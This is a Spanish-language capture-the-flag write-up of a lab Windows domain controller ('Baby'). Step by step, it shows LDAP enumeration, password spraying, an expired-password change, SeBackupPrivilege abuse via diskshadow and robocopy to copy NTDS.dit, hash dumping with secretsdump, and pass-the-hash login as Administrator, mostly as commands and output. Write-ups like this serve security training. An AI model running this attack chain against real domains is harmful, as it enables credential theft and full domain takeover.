### Cadena de ataque

<img src="/budahacksecurity/uploads/md_images/baby/baby2.png" style="max-width:100%; border-radius:8px;">

La máquina de Windows, dificultad easy:

1. Enumeración del servicio LDAP
2. Contraseña en la descripción del usuario
3. Password spraying
4. Cambio de contraseña
5. Privilegio de SeBackup
6. Lectura del NTDS.dit
7. Volcado de hashes

### 1. Enumeración

##### 1.1 Enumeración de puertos
Iniciamos con una enumeración de puertos en busca de vectores y superficies de ataque.

```bash
# rustscan para escanear los puertos del objetivo
rustscan -a $target  --ulimit 5000 -g > scan.txt

# guardamos la salida en la variable ports
ports=$(grep -oP '\[\K[^\]]+' scan.txt)
```

<img src="/budahacksecurity/uploads/md_images/baby/baby.png" style="max-width:100%; border-radius:8px;">

Una vez identificados los puertos abiertos, hacemos un escaneo más detallado para enumerar información sobre dichos puertos:

```bash
sudo nmap -p$ports -sSVC -oN scan2.txt $target -vvv
```

Observamos que el nombre de dominio es **baby.vl** y el nombre del host es **BABYDC**. Vamos a guardarlo en nuestro archivo **/etc/hosts**:

```bash
echo "<IP> baby.vl BABYDC.baby.vl" | sudo tee -a /etc/hosts
```

##### 1.2 Enumeración del SMB - 445/TCP

Al intentar enumerar los `shares` del SMB no logramos obtener acceso ni con el usuario invitado ni con el usuario anonymous:

```bash
╭─󰣇 0xBDA  …/windows/easy/baby
╰─󰆍 ❯ nxc smb 10.129.234.71 -u '' -p '' --shares
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [+] baby.vl\: 
SMB         10.129.234.71   445    BABYDC           [-] Error enumerating shares: STATUS_ACCESS_DENIED

╭─󰣇 0xBDA  …/windows/easy/baby
╰─󰆍 ❯ nxc smb 10.129.234.71 -u guest -p '' --shares
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\guest: STATUS_ACCOUNT_DISABLED 
```

##### 1.3 Enumeración del LDAP - 389/TCP

Empecé enumerando los usuarios del LDAP y encontré que un usuario tiene su contraseña inicial escrita en la descripción:

```
 nxc ldap 10.129.234.71 -u '' -p '' --users                                                     
LDAP        10.129.234.71   389    BABYDC           [*] Windows Server 2022 Build 20348 (name:BABYDC) (domain:baby.vl) (signing:None) (channel binding:No TLS cert) 
LDAP        10.129.234.71   389    BABYDC           [+] baby.vl\: 
LDAP        10.129.234.71   389    BABYDC           [*] Enumerated 9 domain users: baby.vl
LDAP        10.129.234.71   389    BABYDC           -Username-                    -Last PW Set-       -BadPW-  -Description-                                               
LDAP        10.129.234.71   389    BABYDC           Guest                         <never>             0        Built-in account for guest access to the computer/domain    
LDAP        10.129.234.71   389    BABYDC           Jacqueline.Barnett            2021-11-21 10:11:03 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Ashley.Webb                   2021-11-21 10:11:03 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Hugh.George                   2021-11-21 10:11:03 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Leonard.Dyer                  2021-11-21 10:11:03 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Connor.Wilkinson              2021-11-21 10:11:08 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Joseph.Hughes                 2021-11-21 10:11:08 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Kerry.Wilson                  2021-11-21 10:11:08 0                                                                    
LDAP        10.129.234.71   389    BABYDC           Teresa.Bell                   2021-11-21 10:14:37 0        Set initial password to BabyStart123!
```

Ahora que tenemos los usuarios y una contraseña, vamos a hacer **password spraying** a ver si otro usuario tiene la misma contraseña que tenía **Teresa.Bell**:

```
nxc ldap 10.129.234.71 -u '' -p '' --users | sed -n '6,13p' | awk '{print $5}' > user.txt
```

### 2. Explotación

###### 2.1 Password spraying

```
nxc smb 10.129.234.71 -u user.txt -p 'BabyStart123!'  --continue-on-success
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Jacqueline.Barnett:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Ashley.Webb:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Hugh.George:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Leonard.Dyer:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Connor.Wilkinson:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Joseph.Hughes:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Kerry.Wilson:BabyStart123! STATUS_LOGON_FAILURE 
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\Teresa.Bell:BabyStart123! STATUS_LOGON_FAILURE 
```

Observamos que ningún usuario tiene la contraseña de Teresa.Bell, así que seguiremos enumerando el protocolo LDAP. Ahora vamos a ver todos los objetos:

```
nxc ldap 10.129.234.71 -u '' -p '' --query "(objectClass=*)" ""  | grep "Response for object: "
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Administrator,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Guest,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=krbtgt,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Computers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Controllers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Schema Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Enterprise Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Cert Publishers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Users,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Domain Guests,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Group Policy Creator Owners,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=RAS and IAS Servers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Allowed RODC Password Replication Group,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Denied RODC Password Replication Group,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Read-only Domain Controllers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Enterprise Read-only Domain Controllers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Cloneable Domain Controllers,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Protected Users,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Key Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Enterprise Key Admins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=DnsAdmins,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=DnsUpdateProxy,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=dev,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Jacqueline Barnett,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Ashley Webb,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Hugh George,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Leonard Dyer,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Ian Walker,OU=dev,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=it,CN=Users,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Connor Wilkinson,OU=it,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Joseph Hughes,OU=it,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Kerry Wilson,OU=it,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Teresa Bell,OU=it,DC=baby,DC=vl
LDAP                     10.129.234.71   389    BABYDC           [+] Response for object: CN=Caroline Robinson,OU=it,DC=baby,DC=vl
```

Podemos ver que ahora tenemos 2 usuarios más que no teníamos en la lista. Volvemos a probar la contraseña:

```
╭─󰣇 0xBDA  …/windows/easy/baby
╰─󰆍 ❯ nxc smb 10.129.234.71 -u ian.walker -p 'BabyStart123!'              
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\ian.walker:BabyStart123! STATUS_LOGON_FAILURE 

╭─󰣇 0xBDA  …/windows/easy/baby
╰─󰆍 ❯ nxc smb 10.129.234.71 -u caroline.robinson -p 'BabyStart123!'  
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\caroline.robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE 
```

##### 2.2 Cambio de contraseña

Al intentar iniciar sesión con ian y caroline observamos que, en el caso de caroline, la contraseña funciona pero debe ser cambiada (**STATUS_PASSWORD_MUST_CHANGE**):

```
nxc smb 10.129.234.71 -u caroline.robinson -p 'BabyStart123!' -M change-password -o NEWPASS=Password123
SMB         10.129.234.71   445    BABYDC           [*] Windows Server 2022 Build 20348 x64 (name:BABYDC) (domain:baby.vl) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
SMB         10.129.234.71   445    BABYDC           [-] baby.vl\caroline.robinson:BabyStart123! STATUS_PASSWORD_MUST_CHANGE 
CHANGE-P... 10.129.234.71   445    BABYDC           [+] Successfully changed password for caroline.robinson
```

Cambiamos la contraseña con el módulo de netexec **change-password**. Otra alternativa sería utilizar la herramienta **changepasswd.py**:

```
changepasswd.py 'baby.vl/caroline.robinson:BabyStart123!'@$target -newpass 'Password123'
Impacket v0.13.1 - Copyright Fortra, LLC and its affiliated companies 

[*] Changing the password of baby.vl\caroline.robinson
[*] Connecting to DCE/RPC as baby.vl\caroline.robinson
[!] Password is expired or must be changed, trying to bind with a null session.
[*] Connecting to DCE/RPC as null session
[*] Password was changed successfully.'
```

### 3. Post-explotación

Ahora que tenemos el usuario y su contraseña, vamos a loguearnos por medio de WinRM:

```
*Evil-WinRM* PS C:\Users\Caroline.Robinson\Documents> whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                    State
============================= ============================== =======
SeMachineAccountPrivilege     Add workstations to domain     Enabled
SeBackupPrivilege             Back up files and directories  Enabled
SeRestorePrivilege            Restore files and directories  Enabled
SeShutdownPrivilege           Shut down the system           Enabled
SeChangeNotifyPrivilege       Bypass traverse checking       Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set Enabled
```

Observamos que caroline.robinson tiene el privilegio **SeBackupPrivilege**, lo cual nos permite saltarnos las ACL de lectura en cualquier archivo, incluso los bloqueados por el proceso de AD.

##### 3.1 Crear script de diskshadow

En la sesión de evil-winrm:

```powershell
*Evil-WinRM* PS> echo "set context persistent nowriters" > diskshadow.dsh
*Evil-WinRM* PS> echo "add volume c: alias cvol" >> diskshadow.dsh
*Evil-WinRM* PS> echo "create" >> diskshadow.dsh
*Evil-WinRM* PS> echo "expose %cvol% z:" >> diskshadow.dsh
```

##### 3.2 Ejecutar diskshadow

```powershell
*Evil-WinRM* PS> diskshadow /s diskshadow.dsh
```

Esto monta el snapshot como unidad `Z:`.

##### 3.3 Copiar NTDS.dit desde el snapshot

```powershell
*Evil-WinRM* PS> robocopy /b Z:\Windows\NTDS . ntds.dit
```

El flag `/b` usa el modo "backup" de robocopy, que invoca `SeBackupPrivilege` para saltarse los permisos del archivo.

##### 3.4 Extraer el hive SYSTEM (necesario para desencriptar NTDS.dit)

```powershell
*Evil-WinRM* PS> reg save hklm\system C:\Users\Caroline.Robinson\Documents\system.bak
```

Esto no necesita el snapshot porque `reg save` con privilegios de backup también puede leer el hive en uso.

##### 3.5 Descargar ambos archivos a tu máquina

Desde la sesión de evil-winrm:

```powershell
*Evil-WinRM* PS> download ntds.dit
*Evil-WinRM* PS> download system.bak
```

##### 3.6 Extraer los hashes con secretsdump (Impacket)

Ya en tu máquina atacante:

```bash
secretsdump.py -ntds ntds.dit -system system.bak LOCAL
```

Esto te da **todos los hashes NTLM del dominio**, incluyendo el del `Administrator`. Con eso puedes hacer pass-the-hash directo sin necesitar la contraseña en texto plano:

```bash
evil-winrm -i $target -u Administrator -H '<hash_ntlm_extraido>'
```
